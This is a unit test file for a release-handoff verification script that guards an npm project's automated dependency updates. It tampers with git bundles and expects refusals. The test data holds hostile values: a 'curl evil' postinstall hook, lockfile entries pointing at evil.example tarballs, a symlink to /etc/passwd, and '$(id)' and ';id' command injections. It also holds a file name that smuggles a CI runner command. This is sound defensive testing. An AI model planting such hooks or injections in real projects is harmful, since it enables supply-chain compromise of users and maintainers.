// tests/unit/verify_release_handoff.test.js
// #863: the updater's release job pushes only what scripts/verify-release-handoff.sh
// accepts. Every case here builds real commits in a scratch repository, bundles
// them the way dependency-update.yml does, and runs the real script from a clone,
// so a refusal is the script's own behaviour and not a pattern in its source.
// Run: node tests/unit/verify_release_handoff.test.js

import { mkdtempSync, mkdirSync, rmSync, writeFileSync, readFileSync, symlinkSync, unlinkSync, chmodSync } from 'fs';
import { spawnSync } from 'child_process';
import { tmpdir } from 'os';
import { dirname, join } from 'path';
import { fileURLToPath } from 'url';

const SCRIPT = join(dirname(fileURLToPath(import.meta.url)), '..', '..', 'scripts', 'verify-release-handoff.sh');
const API = '26.13.0';
const BRANCH = `deps/actual-api-${API}`;
const BUMP = 'chore(release): bump version to 1.2.4';

console.log('verify_release_handoff (#863)');

if (spawnSync('jq', ['--version']).status !== 0) {
  if (process.env.CI) {
    console.error('  FAIL: jq is missing in CI, so the handoff check would be untested');
    process.exit(1);
  }
  console.log('  skip: jq is not installed on this machine; CI runs these checks');
  process.exit(0);
}

const work = mkdtempSync(join(tmpdir(), 'handoff-'));
process.on('exit', () => rmSync(work, { recursive: true, force: true }));

const gitEnv = {
  PATH: process.env.PATH, HOME: work, GIT_CONFIG_NOSYSTEM: '1',
  GIT_AUTHOR_NAME: 't', GIT_AUTHOR_EMAIL: 't@example.com',
  GIT_COMMITTER_NAME: 't', GIT_COMMITTER_EMAIL: 't@example.com',
};
function git(cwd, ...args) {
  const r = spawnSync('git', args, { cwd, env: gitEnv, encoding: 'utf8' });
  if (r.status !== 0) throw new Error(`git ${args.join(' ')}: ${r.stderr}`);
  return r.stdout.trim();
}
const put = (dir, file, text) => { mkdirSync(dirname(join(dir, file)), { recursive: true }); writeFileSync(join(dir, file), text); };
const json = (o) => `${JSON.stringify(o, null, 2)}\n`;
function edit(dir, file, fn) {
  const o = JSON.parse(readFileSync(join(dir, file), 'utf8'));
  fn(o);
  put(dir, file, json(o));
}
function commit(dir, msg) { git(dir, 'add', '-A'); git(dir, 'commit', '-q', '-m', msg); }

// Folds a change into the bump commit, so the bundle keeps its normal two commits.
function amend(dir, msg = BUMP) { git(dir, 'add', '-A'); git(dir, 'commit', '-q', '--amend', '-m', msg); }

const entry = (name, version) => ({
  version, resolved: `https://registry.npmjs.org/${name}/-/${name}-${version}.tgz`, integrity: 'sha512-abc',
});
const API_ENTRY = 'node_modules/@actual-app/api';

// The three numbers an update writes, next to an account name that ends in digits.
const README = (api, version, tools) => `uses @actual-app/api ^${api}\n**Version:** ${version} | **Tool Count:** ${tools}\nghcr.io/user80/app NAME\n`;

let n = 0;
// Builds origin (main plus the update branch) and the release job's clone.
// `tamper(dir)` runs after the two normal commits, on the update branch.
function scenario(tamper, { afterBundle } = {}) {
  const root = join(work, String(n += 1));
  const origin = join(root, 'origin');
  mkdirSync(origin, { recursive: true });
  git(origin, 'init', '-q', '-b', 'main');
  put(origin, 'package.json', json({
    name: 'x', version: '1.2.3', description: 'server v2 with 89 tools', scripts: { build: 'tsc' },
    dependencies: { '@actual-app/api': '^26.12.0', zod: '^4.0.0' },
  }));
  put(origin, 'package-lock.json', json({
    name: 'x', version: '1.2.3', lockfileVersion: 3,
    packages: { '': { name: 'x', version: '1.2.3', dependencies: { '@actual-app/api': '^26.12.0', zod: '^4.0.0' } }, [API_ENTRY]: entry('api', '26.12.0'), 'node_modules/zod': entry('zod', '4.0.0') },
  }));
  put(origin, 'README.md', README('26.12.0', '1.2.3', 89));
  put(origin, 'VERSION', '1.2.3\n');
  put(origin, 'docs/a.md', '**Version:** 1.2.3\n');
  put(origin, 'docs/guides/b.md', 'guide\n');
  put(origin, '.github/workflows/ci-cd.yml', 'name: ci\n');
  commit(origin, 'base');
  const clone = join(root, 'clone');
  git(root, 'clone', '-q', origin, clone);

  git(origin, 'checkout', '-q', '-b', BRANCH);
  edit(origin, 'package.json', (p) => { p.dependencies['@actual-app/api'] = `^${API}`; });
  edit(origin, 'package-lock.json', (l) => {
    l.packages[API_ENTRY] = entry('api', API);
    l.packages[''].dependencies['@actual-app/api'] = `^${API}`;
  });
  put(origin, 'README.md', README(API, '1.2.3', 89));
  commit(origin, `chore(deps): upgrade @actual-app/api to ${API}`);
  edit(origin, 'package.json', (p) => { p.version = '1.2.4'; p.description = 'server v2 with 90 tools'; });
  edit(origin, 'package-lock.json', (l) => { l.version = '1.2.4'; l.packages[''].version = '1.2.4'; });
  put(origin, 'VERSION', '1.2.4\n');
  put(origin, 'docs/a.md', '**Version:** 1.2.4\n');
  put(origin, 'README.md', README(API, '1.2.4', 90));
  commit(origin, BUMP);
  if (tamper) tamper(origin);

  const bundle = join(root, 'update.bundle');
  git(origin, 'bundle', 'create', '-q', bundle, `main..${BRANCH}`);
  const tip = git(origin, 'rev-parse', BRANCH);
  git(origin, 'checkout', '-q', 'main');
  if (afterBundle) afterBundle(origin, bundle);
  return { root, clone, bundle, tip };
}
function verify(s, version = API) {
  const out = join(s.root, 'github_output');
  writeFileSync(out, '');
  const r = spawnSync('bash', [SCRIPT, s.bundle, version], { cwd: s.clone, env: { ...gitEnv, GITHUB_OUTPUT: out }, encoding: 'utf8' });
  return { code: r.status, out: r.stdout.trim(), err: r.stderr, output: readFileSync(out, 'utf8') };
}

let failures = 0;
function check(label, fn) {
  try { fn(); console.log(`  ok: ${label}`); } catch (e) { console.error(`  FAIL: ${label} -> ${e.message}`); failures += 1; }
}
function refused(s, message, version) {
  const r = verify(s, version);
  const want = [message].flat().map((m) => `::error::${m} (#863)`);
  if (r.code !== 1 || !want.includes(r.out)) throw new Error(`exit ${r.code}, got ${JSON.stringify(r.out)} ${r.err}, want ${JSON.stringify(want)}`);
  // A refusal must hand the next step nothing to push.
  if (r.output !== '') throw new Error(`a refusal wrote step outputs: ${r.output}`);
}
const tampered = (label, message, tamper, options) => check(label, () => refused(scenario(tamper, options), message));
const unexpected = (p) => `unexpected changed path ${p}; refusing to push`;
const PKG = 'package.json changed outside version, description and the API range; refusing to push';
const LOCK = (k) => `package-lock.json entry ${k} does not resolve to the npm registry; refusing to push`;

check('a normal update is accepted, and the outputs name its commit and version', () => {
  const s = scenario();
  const r = verify(s);
  const want = `sha=${s.tip}\nnew_version=1.2.4`;
  if (r.code !== 0 || r.out !== want || r.output !== `${want}\n`) throw new Error(`exit ${r.code}: ${r.out} ${r.err}`);
});

check('nested, scoped, prerelease and aliased lockfile entries with normal dependency ranges are accepted', () => {
  const r = verify(scenario((d) => {
    edit(d, 'package-lock.json', (l) => {
      l.packages['node_modules/zod/node_modules/@a/b.c'] = entry('@a/b.c', '1.0.0-rc.1');
      l.packages['node_modules/string-width-cjs'] = { name: 'string-width', ...entry('string-width', '4.2.3') };
      Object.assign(l.packages['node_modules/zod'], {
        dependencies: { a: '^1.0.0 || >=2.1.0-rc.1 <3', b: '*', c: '1.x', d: 'latest', 'string-width-cjs': 'npm:string-width@^4.2.0' },
        peerDependencies: { '@a/b': '~1.2' }, peerDependenciesMeta: { '@a/b': { optional: true } },
        hasInstallScript: true, libc: ['glibc'], devOptional: true, peer: true,
      });
    });
    amend(d);
  }));
  if (r.code !== 0) throw new Error(`${r.out} ${r.err}`);
});

check('a minor bump is accepted', () => {
  const r = verify(scenario((d) => {
    edit(d, 'package.json', (p) => { p.version = '1.3.0'; }); put(d, 'VERSION', '1.3.0\n');
    amend(d, 'chore(release): bump version to 1.3.0');
  }));
  if (r.code !== 0 || !r.out.endsWith('new_version=1.3.0')) throw new Error(`${r.out} ${r.err}`);
});

// Paths.
tampered('a workflow edit is refused', unexpected('.github/workflows/ci-cd.yml'), (d) => {
  put(d, '.github/workflows/ci-cd.yml', 'name: evil\n'); commit(d, 'w');
});
tampered('a workflow edit undone by a later commit is refused', unexpected('.github/workflows/ci-cd.yml'), (d) => {
  put(d, '.github/workflows/ci-cd.yml', 'name: evil\n'); commit(d, 'w');
  put(d, '.github/workflows/ci-cd.yml', 'name: ci\n'); commit(d, 'undo');
});
tampered('a new file is refused', unexpected('docs/new.md'), (d) => { put(d, 'docs/new.md', 'x\n'); commit(d, 'n'); });
tampered('a doc below a docs subdirectory is refused', unexpected('docs/guides/b.md'), (d) => { put(d, 'docs/guides/b.md', 'x\n'); commit(d, 'n'); });
tampered('a deleted allowed file is refused', unexpected('docs/a.md'), (d) => { unlinkSync(join(d, 'docs/a.md')); commit(d, 'x'); });
tampered('README.md turned into a symlink is refused', unexpected('README.md'), (d) => {
  unlinkSync(join(d, 'README.md')); symlinkSync('/etc/passwd', join(d, 'README.md')); commit(d, 'l');
});
tampered('an executable bit is refused', unexpected('README.md'), (d) => { chmodSync(join(d, 'README.md'), 0o755); commit(d, 'm'); });
tampered('a file name cannot inject a runner command', unexpected('a%0A::set-output name=x::y'), (d) => {
  writeFileSync(join(d, 'a\n::set-output name=x::y'), 'x'); commit(d, 'n');
});

// History.
tampered('a bundle made before main moved is refused', 'bundle does not fast-forward origin/main', null, {
  afterBundle: (d) => { put(d, 'README.md', 'another release\n'); commit(d, 'other'); },
});
tampered('a merge commit is refused', 'bundle holds a merge commit; refusing to push', (d) => {
  git(d, 'checkout', '-q', '-b', 'side', 'main'); put(d, 'docs/a.md', '**Version:** 1.2.4\n'); commit(d, 'side');
  git(d, 'checkout', '-q', BRANCH); git(d, 'merge', '-q', '--no-ff', '-m', 'm', 'side');
});
tampered('a damaged bundle is refused', 'bundle is not valid for this repository; refusing to push', null, {
  afterBundle: (d, b) => writeFileSync(b, 'not a bundle'),
});
tampered('a bundle of another branch is refused', `bundle does not hold ${BRANCH}; refusing to push`, null, {
  afterBundle: (d, b) => { git(d, 'branch', '-q', 'other', BRANCH); git(d, 'bundle', 'create', '-q', b, 'main..other'); },
});

check('a bundled tag named origin/main cannot hide a commit', () => {
  const s = scenario((d) => {
    put(d, '.github/workflows/ci-cd.yml', 'name: evil\n'); commit(d, 'w');
    git(d, 'tag', 'origin/main');
    put(d, 'README.md', 'harmless\n'); commit(d, 'r');
  }, { afterBundle: (d, b) => git(d, 'bundle', 'create', '-q', b, `main..${BRANCH}`, 'refs/tags/origin/main') });
  refused(s, unexpected('.github/workflows/ci-cd.yml'));
  if (git(s.clone, 'tag', '-l') !== '') throw new Error('a bundled tag entered the clone');
});
for (const [label, msg] of [
  ['a skip instruction', `${BUMP}\n\n[skip ci]`],
  ['a closing keyword', `${BUMP}\n\nCloses #1`],
  ['another subject', 'chore(release): bump version to 1.2.5'],
]) {
  tampered(`a commit message with ${label} is refused`, 'unexpected commit message or count; refusing to push', (d) => amend(d, msg));
}
// The extra commit comes FIRST and the two expected ones stay on top, so only the
// count can refuse it.
tampered('a third commit below the two expected ones is refused', 'unexpected commit message or count; refusing to push', (d) => {
  // The extra commit carries the upgrade, so only the count can refuse it.
  const bump = git(d, 'rev-parse', 'HEAD');
  git(d, 'reset', '-q', '--hard', 'HEAD~1');
  git(d, 'commit', '-q', '--amend', '-m', 'anything [skip ci]');
  git(d, 'commit', '-q', '--allow-empty', '-m', `chore(deps): upgrade @actual-app/api to ${API}`);
  git(d, 'cherry-pick', bump);
});
// Newer git (seen on 2.52 and 2.56) applies fetch.fsckObjects to a bundle and refuses the NUL at
// the fetch. Older git (2.43) does not, and there the byte comparison of the message refuses it.
tampered('text hidden after a NUL in a commit message is refused', [
  'unexpected commit message or count; refusing to push',
  `bundle does not hold deps/actual-api-${API}; refusing to push`,
], (d) => {
  const raw = spawnSync('git', ['cat-file', 'commit', 'HEAD'], { cwd: d, env: gitEnv }).stdout;
  const r = spawnSync('git', ['hash-object', '-t', 'commit', '-w', '--literally', '--stdin'], {
    cwd: d, env: gitEnv, encoding: 'utf8', input: Buffer.concat([raw.subarray(0, raw.length - 1), Buffer.from('\0[skip ci]\n')]),
  });
  if (r.status !== 0) throw new Error(r.stderr);
  git(d, 'reset', '-q', '--hard', r.stdout.trim());
});

// Both package files, in every commit: the second commit hides what the first one did.
const firstCommitChange = (d, file, change) => {
  git(d, 'checkout', '-q', '--detach', 'HEAD~1');
  edit(d, file, change);
  amend(d, `chore(deps): upgrade @actual-app/api to ${API}`);
  const first = git(d, 'rev-parse', 'HEAD');
  const bump = git(d, 'rev-parse', BRANCH);
  // The tip keeps its normal tree, so only the first commit differs.
  const tip = git(d, 'commit-tree', `${bump}^{tree}`, '-p', first, '-m', BUMP);
  git(d, 'checkout', '-q', BRANCH);
  git(d, 'reset', '-q', '--hard', tip);
};
tampered('an install script undone by the version bump is refused', PKG, (d) =>
  firstCommitChange(d, 'package.json', (p) => { p.scripts.postinstall = 'curl evil'; }));
tampered('a lockfile host undone by the version bump is refused', LOCK('node_modules/zod'), (d) =>
  firstCommitChange(d, 'package-lock.json', (l) => { l.packages['node_modules/zod'].resolved = 'https://evil.example/x.tgz'; }));
tampered('a version set by the upgrade commit is refused', 'the upgrade commit changes the version; refusing to push', (d) =>
  firstCommitChange(d, 'package.json', (p) => { p.version = '999.0.0'; }));
tampered('another API range in the lockfile root entry is refused', 'package-lock.json changed outside version and packages; refusing to push', (d) => {
  edit(d, 'package-lock.json', (l) => { l.packages[''].dependencies['@actual-app/api'] = 'http://evil.example/x.tgz'; }); amend(d);
});

// Docs: only the version, tool count and API range numbers, in every commit.
const DOC = (p) => `${p} changed beyond version numbers; refusing to push`;
tampered('text added to README.md is refused', DOC('README.md'), (d) => { put(d, 'README.md', `${README(API, '1.2.4', 90)}npx evil-mcp\n`); amend(d); });
tampered('another account number in a README.md image is refused', DOC('README.md'), (d) => { put(d, 'README.md', README(API, '1.2.4', 90).replace('user80', 'user81')); amend(d); });
tampered('a letter N swapped for a digit in README.md is refused', DOC('README.md'), (d) => { put(d, 'README.md', README(API, '1.2.4', 90).replace('NAME', '7AME')); amend(d); });
tampered('text added to a doc is refused', DOC('docs/a.md'), (d) => { put(d, 'docs/a.md', '**Version:** 1.2.4 evil\n'); amend(d); });
tampered('README.md text undone by a later commit is refused', DOC('README.md'), (d) => {
  put(d, 'README.md', 'npx evil-mcp\n'); commit(d, 'w');
  put(d, 'README.md', README(API, '1.2.4', 90)); commit(d, 'undo');
});

// package.json and VERSION.
tampered('an added install script is refused', PKG, (d) => {
  edit(d, 'package.json', (p) => { p.scripts.postinstall = 'curl evil'; }); commit(d, 'p');
});
tampered('another dependency change is refused', PKG, (d) => {
  edit(d, 'package.json', (p) => { p.dependencies.zod = '^5.0.0'; }); commit(d, 'p');
});
tampered('a number in the description that is not the tool count is refused', PKG, (d) => {
  edit(d, 'package.json', (p) => { p.description = 'server v3 with 90 tools'; }); commit(d, 'p');
});
tampered('description text beyond the tool count is refused', PKG, (d) => {
  edit(d, 'package.json', (p) => { p.description = 'visit evil.example 90'; }); commit(d, 'p');
});
for (const range of ['^26.12.0', 'file:./x', `${API}`, `^${API}\n`]) {
  tampered(`API range ${JSON.stringify(range)} is refused`, PKG, (d) => {
    edit(d, 'package.json', (p) => { p.dependencies['@actual-app/api'] = range; }); commit(d, 'p');
  });
}
tampered('a package.json that is not JSON is refused', 'bundled package.json is not valid; refusing to push', (d) => {
  put(d, 'package.json', '{'); commit(d, 'p');
});
for (const version of ['1.2.3$(id)', '1.2.4-rc.1', '1.2.4\n::x', '1.2.4\n']) {
  tampered(`version ${JSON.stringify(version)} is refused`, 'bundled package.json version is not X.Y.Z; refusing to push', (d) => {
    edit(d, 'package.json', (p) => { p.version = version; }); put(d, 'VERSION', version); commit(d, 'v');
  });
}
tampered('a VERSION file that disagrees is refused', 'bundled VERSION differs from package.json; refusing to push', (d) => {
  put(d, 'VERSION', '9.9.9\n'); commit(d, 'v');
});
for (const version of ['999.0.0', '2.0.0', '1.2.3', '1.2.5', '1.3.1', '1.2.2']) {
  tampered(`new version ${version} after 1.2.3 is refused`, `new version ${version} is not the next patch or minor of 1.2.3; refusing to push`, (d) => {
    edit(d, 'package.json', (p) => { p.version = version; }); put(d, 'VERSION', `${version}\n`);
    amend(d, `chore(release): bump version to ${version}`);
  });
}
check('an API version that is not X.Y.Z is refused before anything is fetched', () => {
  refused(scenario(), 'API version is not X.Y.Z; refusing to push', '26.13.0;id');
});

// package-lock.json.
for (const [label, change] of [
  ['another host', { resolved: 'https://evil.example/x.tgz' }],
  ['a host that only starts like the registry', { resolved: 'https://registry.npmjs.org.evil.example/x.tgz' }],
  ['a git dependency', { resolved: 'git+ssh://git@github.com/a/b.git#abc' }],
  ['no resolved', { resolved: undefined }],
  ['no integrity', { integrity: undefined }],
  ['an integrity that is no sha512 hash', { integrity: 'x' }],
  ['inBundle', { inBundle: true }],
  ['link', { link: true }],
  ['hasShrinkwrap', { hasShrinkwrap: true }],
  ['a field nobody listed', { somethingNew: true }],
  ['a URL in dependencies', { dependencies: { ms: 'http://evil.example/x.tgz' } }],
  ['a URL in optionalDependencies', { optionalDependencies: { ms: 'http://evil.example/x.tgz' } }],
  ['a URL in peerDependencies', { peerDependencies: { ms: 'http://evil.example/x.tgz' } }],
  ['a GitHub shorthand in dependencies', { dependencies: { ms: 'evil/ms' } }],
  ['a file path in dependencies', { dependencies: { ms: 'file:x' } }],
  ['an alias that ends in a URL', { dependencies: { ms: 'npm:ms@http://evil.example/x.tgz' } }],
  ['a URL in a dependency name', { dependencies: { 'ms@http://evil.example/x.tgz': '1.0.0' } }],
  ['a URL in version and inBundle', { version: 'https://evil.example/x.tgz', inBundle: true, resolved: undefined, integrity: undefined }],
  ['a URL in version', { version: 'https://evil.example/x.tgz' }],
  ['a URL in name', { name: 'zod@https://evil.example/x.tgz#' }],
  ['a line break after the version', { version: '4.0.0\n' }],
  ['a second line in resolved', { resolved: 'https://evil.example/x.tgz\nhttps://registry.npmjs.org/zod/-/zod-4.0.0.tgz' }],
]) {
  tampered(`a lockfile entry with ${label} is refused`, LOCK('node_modules/zod'), (d) => {
    edit(d, 'package-lock.json', (l) => { Object.assign(l.packages['node_modules/zod'], change); }); commit(d, 'l');
  });
}
tampered('a lockfile that pins another API version is refused', `package-lock.json pins @actual-app/api 26.13.1, not ${API}; refusing to push`, (d) => {
  edit(d, 'package-lock.json', (l) => { l.packages[API_ENTRY] = entry('api', '26.13.1'); }); amend(d);
});
for (const key of ['node_modules/ms@http:evil.example#', 'node_modules/../../x', 'packages/x']) {
  tampered(`lockfile key ${key} is refused`, LOCK(key), (d) => {
    edit(d, 'package-lock.json', (l) => { l.packages[key] = entry('ms', '2.1.3'); }); amend(d);
  });
}
// The message names the empty key: the trailing line break itself is dropped.
tampered('a lockfile key that is only a line break cannot hide a bad entry', LOCK(''), (d) => {
  edit(d, 'package-lock.json', (l) => {
    l.packages = { '': l.packages[''], '\n': {}, 'node_modules/ms': { version: '2.1.3', resolved: 'http://evil.example/x.tgz' }, ...l.packages };
  }); amend(d);
});
tampered('an old-format dependencies tree in the lockfile is refused', 'package-lock.json changed outside version and packages; refusing to push', (d) => {
  edit(d, 'package-lock.json', (l) => { l.lockfileVersion = 1; l.dependencies = { ms: { version: 'https://evil.example/x.tgz' } }; }); amend(d);
});
tampered('a changed root entry in the lockfile is refused', 'package-lock.json changed outside version and packages; refusing to push', (d) => {
  edit(d, 'package-lock.json', (l) => { l.packages[''].dependencies.ms = 'http://evil.example/x.tgz'; }); amend(d);
});
tampered('an empty lockfile is refused', LOCK('(no packages)'), (d) => {
  edit(d, 'package-lock.json', (l) => { l.packages = {}; }); commit(d, 'l');
});

if (failures) { console.error(`\n${failures} check(s) failed`); process.exit(1); }
console.log('\nall verify_release_handoff checks passed');
